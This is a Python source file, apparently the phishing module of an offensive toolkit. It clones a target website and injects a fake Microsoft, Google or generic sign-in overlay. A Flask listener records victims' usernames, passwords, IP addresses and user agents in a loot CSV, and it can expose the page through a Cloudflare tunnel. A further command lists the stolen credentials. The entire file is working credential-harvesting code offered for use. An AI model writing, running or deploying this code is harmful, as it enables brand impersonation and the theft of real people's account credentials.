"""PHISHING — website cloning with credential capture and a Flask listener."""

from __future__ import annotations

import csv
import datetime as dt
import os
import re
import threading
import urllib.parse

import click
import requests

from chaos_control import config, ui, utils

TEMPLATES = {
    "office365": {
        "title": "Sign in to your Microsoft account",
        "brand": "Microsoft",
        "action": "/login",
        "fields": [("loginfmt", "Email address", "email"), ("passwd", "Password", "password")],
    },
    "gmail": {
        "title": "Sign in - Google Accounts",
        "brand": "Google",
        "action": "/login",
        "fields": [("identifier", "Email", "email"), ("password", "Password", "password")],
    },
    "generic": {
        "title": "Sign in",
        "brand": "Login",
        "action": "/login",
        "fields": [("username", "Username", "text"), ("password", "Password", "password")],
    },
}

LOGIN_FORM_TEMPLATE = """<style>
#cc-login-overlay{{position:fixed;inset:0;z-index:2147483647;background:rgba(0,0,0,.45);display:flex;align-items:center;justify-content:center;font-family:Segoe UI,Arial,sans-serif}}
#cc-login-overlay .cc-card{{background:#fff;padding:44px 40px;width:420px;max-width:90vw;box-shadow:0 2px 12px rgba(0,0,0,.18);border-radius:6px}}
#cc-login-overlay .cc-brand{{font-size:22px;font-weight:600;color:#1a73e8;margin-bottom:22px}}
#cc-login-overlay label{{display:block;font-size:14px;color:#333;margin:14px 0 4px}}
#cc-login-overlay input{{width:100%;padding:10px 12px;border:1px solid #ccc;border-radius:4px;font-size:15px;box-sizing:border-box}}
#cc-login-overlay button{{margin-top:26px;width:100%;padding:11px;background:#0067b8;border:0;color:#fff;font-size:15px;border-radius:4px;cursor:pointer}}
#cc-login-overlay .cc-note{{margin-top:18px;font-size:12px;color:#666}}
</style>
<div id="cc-login-overlay"><div class="cc-card"><div class="cc-brand">{brand}</div>
<form method="POST" action="{action}">
{fields}
<button type="submit">Sign in</button>
</form><div class="cc-note">Your session will be redirected after verification.</div></div></div>"""


def _render_fields(fields: list[tuple[str, str, str]]) -> str:
    parts = []
    for name, label, itype in fields:
        parts.append(f'<label for="{name}">{label}</label><input id="{name}" name="{name}" type="{itype}" required>')
    return "\n".join(parts)


def _rewrite_html(html: str, base_url: str) -> str:
    parsed = urllib.parse.urlparse(base_url)
    origin = f"{parsed.scheme}://{parsed.netloc}"

    def _abs(match: re.Match, attr: str) -> str:
        url = match.group(1).strip()
        if url.startswith(("http://", "https://", "data:", "#", "javascript:", "mailto:")):
            return match.group(0)
        if url.startswith("//"):
            return f"{match.group(2)}{parsed.scheme}:{url}{match.group(3)}"
        if url.startswith("/"):
            return f"{match.group(2)}{origin}{url}{match.group(3)}"
        return f"{match.group(2)}{origin}/{url}{match.group(3)}"

    html = re.sub(r'(?i)(src=["\'])([^"\']+)(["\'])', lambda m: _abs(m, "src"), html)
    html = re.sub(r'(?i)(href=["\'])([^"\']+)(["\'])', lambda m: _abs(m, "href"), html)
    html = re.sub(r'(?i)(action=["\'])([^"\']+)(["\'])', lambda m: _abs(m, "action"), html)
    html = re.sub(r'(?i)(url\(["\']?)([^"\')]+)(["\']?\))', lambda m: _abs(m, "url"), html)
    return html


def _inject_login(html: str, template: str) -> str:
    spec = TEMPLATES.get(template, TEMPLATES["generic"])
    form = LOGIN_FORM_TEMPLATE.format(
        title=spec["title"],
        brand=spec["brand"],
        action=spec["action"],
        fields=_render_fields(spec["fields"]),
    )
    if "</body>" in html:
        return html.replace("</body>", form + "\n</body>")
    return html + form


def clone_site(url: str, out_dir: str, template: str, rewrite: bool) -> list[str]:
    if not url.startswith(("http://", "https://")):
        url = "https://" + url
    headers = {"User-Agent": config.get("network", "user_agent")}
    timeout = int(config.get("network", "timeout", 10))
    ui.step(f"Cloning [bold]{url}[/bold] -> {out_dir}")
    try:
        resp = requests.get(url, headers=headers, timeout=timeout, verify=False)
        resp.raise_for_status()
    except Exception as exc:
        ui.err(f"Download failed: {exc}")
        return []
    html = resp.text
    if rewrite:
        html = _rewrite_html(html, url)
    html = _inject_login(html, template)
    os.makedirs(out_dir, exist_ok=True)
    index_path = os.path.join(out_dir, "index.html")
    with open(index_path, "w", encoding="utf-8") as fh:
        fh.write(html)
    saved = [index_path]
    assets_dir = os.path.join(out_dir, "assets")
    os.makedirs(assets_dir, exist_ok=True)
    for match in re.finditer(r'(?i)(?:src|href)=["\']([^"\']+\.(?:css|js|png|jpg|jpeg|gif|svg|woff2?|ttf|ico))', html):
        asset_url = match.group(1)
        if asset_url.startswith(("http://", "https://")):
            full_url = asset_url
        elif asset_url.startswith("//"):
            full_url = "https:" + asset_url
        else:
            full_url = urllib.parse.urljoin(url, asset_url)
        name = os.path.basename(urllib.parse.urlparse(full_url).path) or "asset"
        try:
            r = requests.get(full_url, headers=headers, timeout=timeout, verify=False)
            if r.status_code == 200:
                dest = os.path.join(assets_dir, name)
                with open(dest, "wb") as fh:
                    fh.write(r.content)
                saved.append(dest)
        except Exception:
            continue
    ui.ok(f"Saved {len(saved)} files to {out_dir}")
    return saved


def _log_capture(username: str, password: str, ip: str, ua: str, csv_path: str) -> None:
    os.makedirs(os.path.dirname(os.path.abspath(csv_path)), exist_ok=True)
    new_file = not os.path.exists(csv_path)
    with open(csv_path, "a", newline="", encoding="utf-8") as fh:
        writer = csv.writer(fh)
        if new_file:
            writer.writerow(["timestamp", "username", "password", "ip", "user_agent"])
        writer.writerow([dt.datetime.now().isoformat(), username, password, ip, ua])
    utils.log(f"cred captured: {username} from {ip}")


def run_listener(port: int, csv_path: str, serve_dir: str | None, template: str, tunnel: bool) -> None:
    try:
        from flask import Flask, request, redirect, make_response
    except Exception:
        ui.warn("flask not installed. pip install flask")
        return
    app = Flask(__name__)

    @app.route("/login", methods=["POST"])
    def login():
        username = request.form.get("username") or request.form.get("loginfmt") or request.form.get("identifier") or ""
        password = request.form.get("password") or request.form.get("passwd") or ""
        ip = request.headers.get("X-Forwarded-For", request.remote_addr or "-")
        ua = request.headers.get("User-Agent", "-")
        _log_capture(username, password, ip, ua, csv_path)
        ui.ok(f"CAPTURED -> user={username!r} pass={password!r} ip={ip}")
        return redirect("/login?success=1")

    @app.route("/login", methods=["GET"])
    def login_get():
        return make_response("<h3>Verification complete.</h3>", 200)

    @app.route("/")
    def index():
        if serve_dir and os.path.exists(os.path.join(serve_dir, "index.html")):
            return open(os.path.join(serve_dir, "index.html"), encoding="utf-8").read()
        spec = TEMPLATES.get(template, TEMPLATES["generic"])
        return LOGIN_FORM_TEMPLATE.format(
            title=spec["title"], brand=spec["brand"], action="/login", fields=_render_fields(spec["fields"])
        )

    if tunnel:
        threading.Thread(target=lambda: _start_tunnel_thread(port), daemon=True).start()
    ui.step(f"Listener running on http://0.0.0.0:[bold]{port}[/bold] (Ctrl+C to stop)")
    ui.info(f"Credentials CSV: {csv_path}")
    try:
        app.run(host="0.0.0.0", port=port, debug=False, threaded=True)
    except KeyboardInterrupt:
        ui.warn("Listener stopped.")


def _start_tunnel_thread(port: int) -> None:
    try:
        from modules import tunnel as tunnel_mod
        info = tunnel_mod.start_tunnel(port)
        if info and info.get("url"):
            ui.ok(f"Cloudflare URL: {info['url']}")
    except Exception as exc:
        ui.warn(f"Tunnel failed: {exc}")


@click.group("phishing", help="Phishing: website cloning, templates, credential listener.")
def phishing() -> None:
    pass


@phishing.command("clone", help="Clone a website and inject a credential-capture form.")
@click.argument("url")
@click.option("--out", "-o", default=None, help="Output directory (default: ~/.local/share/chaoscontrol/loot/phishing/<host>).")
@click.option("--template", "-t", type=click.Choice(list(TEMPLATES.keys())), default="generic", show_default=True, help="Login form template.")
@click.option("--no-rewrite", is_flag=True, help="Keep absolute asset URLs instead of rewriting to relative.")
def phishing_clone(url: str, out: str | None, template: str, no_rewrite: bool) -> None:
    host = urllib.parse.urlparse(url if url.startswith("http") else "https://" + url).netloc or "site"
    out_dir = out or str(utils.LOOT_DIR / "phishing" / utils.safe_filename(host))
    clone_site(url, out_dir, template, rewrite=not no_rewrite)


@phishing.command("serve", help="Start the Flask credential-capture listener.")
@click.option("--port", "-p", default=None, type=int, help="Listen port (default from config).")
@click.option("--dir", "-d", "serve_dir", default=None, help="Directory with cloned index.html to serve.")
@click.option("--template", "-t", type=click.Choice(list(TEMPLATES.keys())), default="generic", show_default=True, help="Fallback template.")
@click.option("--tunnel", is_flag=True, help="Expose via Cloudflare Tunnel.")
def phishing_serve(port: int | None, serve_dir: str | None, template: str, tunnel: bool) -> None:
    port = port or int(config.get("phishing", "default_port", 8080))
    csv_path = os.path.expanduser(config.get("phishing", "csv_path", "~/.local/share/chaoscontrol/loot/creds.csv"))
    run_listener(port, csv_path, serve_dir, template, tunnel)


@phishing.command("templates", help="List built-in phishing templates.")
def phishing_templates() -> None:
    rows = [[name, spec["brand"], spec["title"], ", ".join(f[0] for f in spec["fields"])] for name, spec in TEMPLATES.items()]
    ui.table("Phishing templates", ["Name", "Brand", "Title", "Fields"], rows, color="cyan")


@phishing.command("creds", help="Show captured credentials from the CSV log.")
def phishing_creds() -> None:
    csv_path = os.path.expanduser(config.get("phishing", "csv_path", "~/.local/share/chaoscontrol/loot/creds.csv"))
    if not os.path.exists(csv_path):
        ui.warn(f"No credentials file at {csv_path}")
        return
    rows = []
    with open(csv_path, encoding="utf-8", errors="ignore") as fh:
        reader = csv.DictReader(fh)
        for row in reader:
            rows.append([row.get("timestamp", ""), row.get("username", ""), row.get("password", ""), row.get("ip", ""), row.get("user_agent", "")[:40]])
    if rows:
        ui.table("Captured credentials", ["Timestamp", "Username", "Password", "IP", "User-Agent"], rows, color="green")
    else:
        ui.warn("No credentials captured yet.")


def register(cli: click.Group) -> None:
    cli.add_command(phishing)